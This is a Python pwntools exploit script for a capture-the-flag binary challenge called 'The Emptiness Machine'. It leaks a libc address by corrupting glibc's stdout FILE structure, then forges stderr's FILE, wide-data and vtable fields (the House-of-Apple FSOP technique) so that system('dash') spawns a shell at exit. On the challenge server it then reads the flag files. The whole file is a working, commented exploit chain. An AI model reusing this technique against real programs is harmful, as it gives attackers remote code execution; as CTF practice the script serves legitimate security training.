#!/usr/bin/env python3
"""The Emptiness Machine: stdout disclosure + stderr House-of-Apple FSOP."""

from pathlib import Path

from pwn import ELF, args, context, log, p32, p64, process, remote, u64


TARGET_DIR = Path("/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine")
BINARY = TARGET_DIR / "the_emptiness_machine"
GLIBC_DIR = TARGET_DIR / "glibc"
LOADER = GLIBC_DIR / "ld-linux-x86-64.so.2"
LIBC_PATH = GLIBC_DIR / "libc.so.6"

HOST = "154.57.164.67"
PORT = 30121

FIRST_PROMPT = b"Rin's interaction: "
SCANF_WHITESPACE = {0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x20}

context.binary = ELF(str(BINARY), checksec=False)
libc = ELF(str(LIBC_PATH), checksec=False)
context.log_level = "debug" if args.DEBUG else "info"


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(
        [str(LOADER), "--library-path", str(GLIBC_DIR), str(BINARY)],
        cwd=str(TARGET_DIR),
    )


def stdout_leak_payload():
    # _flags = 0xfbad1800; clear read pointers; partially lower write_base.
    # scanf appends a NUL after byte 33, producing the observed disclosure.
    payload = p32(0xFBAD1800) + p32(0) + p64(0) * 3 + b"\x00"
    assert len(payload) == 33
    assert not (set(payload) & SCANF_WHITESPACE)
    return payload


def parse_libc_base(data):
    # The corrupted stdout emits libc FILE state. Find the permitted
    # _IO_wfile_jumps pointer without relying on a fixed banner length.
    target_low = libc.sym["_IO_wfile_jumps"] & 0xFFF
    for offset in range(0, len(data) - 7):
        value = u64(data[offset : offset + 8])
        base = value - libc.sym["_IO_wfile_jumps"]
        if (
            (value & 0xFFF) == target_low
            and base & 0xFFF == 0
            and 0x0000700000000000 <= base < 0x0000800000000000
        ):
            log.success(
                f"_IO_wfile_jumps leak at output offset {offset:#x}: {value:#x}"
            )
            return base
    raise ValueError("no validated _IO_wfile_jumps pointer in stdout disclosure")


def stderr_fsop_payload(libc_base):
    stderr = libc_base + libc.sym["_IO_2_1_stderr_"]
    system = libc_base + libc.sym["system"]
    wfile_jumps = libc_base + libc.sym["_IO_wfile_jumps"]

    # Treat stderr-0x10 as _IO_wide_data. Relevant aliases:
    # wide write_base -> stderr+0x08
    # wide write_ptr  -> stderr+0x10
    # wide buf_base   -> stderr+0x20
    # wide vtable     -> stderr+0xd0
    wide_data = stderr - 0x10

    # The fake wide vtable lives at stderr+0x18. Its __doallocate slot at
    # +0x68 therefore aliases stderr+0x80, where system is stored.
    fake_wide_vtable = stderr + 0x18

    fake = bytearray(0xE0)
    # 'd' (0x64) clears _IO_UNBUFFERED (0x2) and _IO_NO_WRITES (0x8).
    fake[0:5] = b"dash\x00"

    # Exit flush predicate for mode > 0:
    # wide_data->_IO_write_ptr > wide_data->_IO_write_base.
    fake[0x08:0x10] = p64(0)
    fake[0x10:0x18] = p64(1)

    # _IO_wfile_overflow calls _IO_wdoallocbuf when wide buf_base is NULL.
    fake[0x20:0x28] = p64(0)

    # Fake wide-vtable __doallocate entry.
    fake[0x80:0x88] = p64(system)

    # Main FILE fields.
    fake[0x88:0x90] = p64(stderr + 0x90)  # zeroed writable lock storage
    fake[0xA0:0xA8] = p64(wide_data)
    fake[0xC0:0xC4] = p32(1)
    fake[0xD0:0xD8] = p64(fake_wide_vtable)
    fake[0xD8:0xE0] = p64(wfile_jumps)  # passes _IO_vtable_check

    bad = [(i, byte) for i, byte in enumerate(fake) if byte in SCANF_WHITESPACE]
    if bad:
        raise ValueError(f"ASLR produced scanf whitespace bytes: {bad}")

    log.info(f"libc base: {libc_base:#x}")
    log.info(f"stderr: {stderr:#x}")
    log.info(f"system: {system:#x}")
    log.info(f"_IO_wfile_jumps: {wfile_jumps:#x}")
    return bytes(fake)


def exploit_once(io):
    io.recvuntil(FIRST_PROMPT)
    io.sendline(stdout_leak_payload())
    disclosure = io.recvrepeat(0.75)
    libc_base = parse_libc_base(disclosure)
    payload = stderr_fsop_payload(libc_base)
    io.sendline(payload)
    return libc_base


def verify_local(io):
    marker = b"EMPTINESS_MACHINE_PWNED"
    io.sendline(b"echo " + marker)
    output = io.recvuntil(marker, timeout=5)
    if marker not in output:
        raise RuntimeError(f"local shell marker missing: {output!r}")
    log.success("local deterministic shell marker observed")
    io.sendline(b"exit")


def retrieve_flag(io):
    io.sendline(b"cat flag* 2>/dev/null; cat /flag* 2>/dev/null")
    output = io.recvrepeat(3)
    log.info(f"remote shell output: {output!r}")
    return output


def main():
    # ASLR-derived pointers are encoded inside %s input. Retry if any address
    # contains a scanf whitespace byte.
    for attempt in range(1, 33):
        io = start()
        try:
            exploit_once(io)
            if args.REMOTE:
                print(retrieve_flag(io).decode(errors="replace"))
            else:
                verify_local(io)
            io.close()
            return
        except ValueError as exc:
            log.warning(f"attempt {attempt}: {exc}; retrying")
            io.close()
    raise RuntimeError("no whitespace-safe ASLR layout after 32 attempts")


if __name__ == "__main__":
    main()
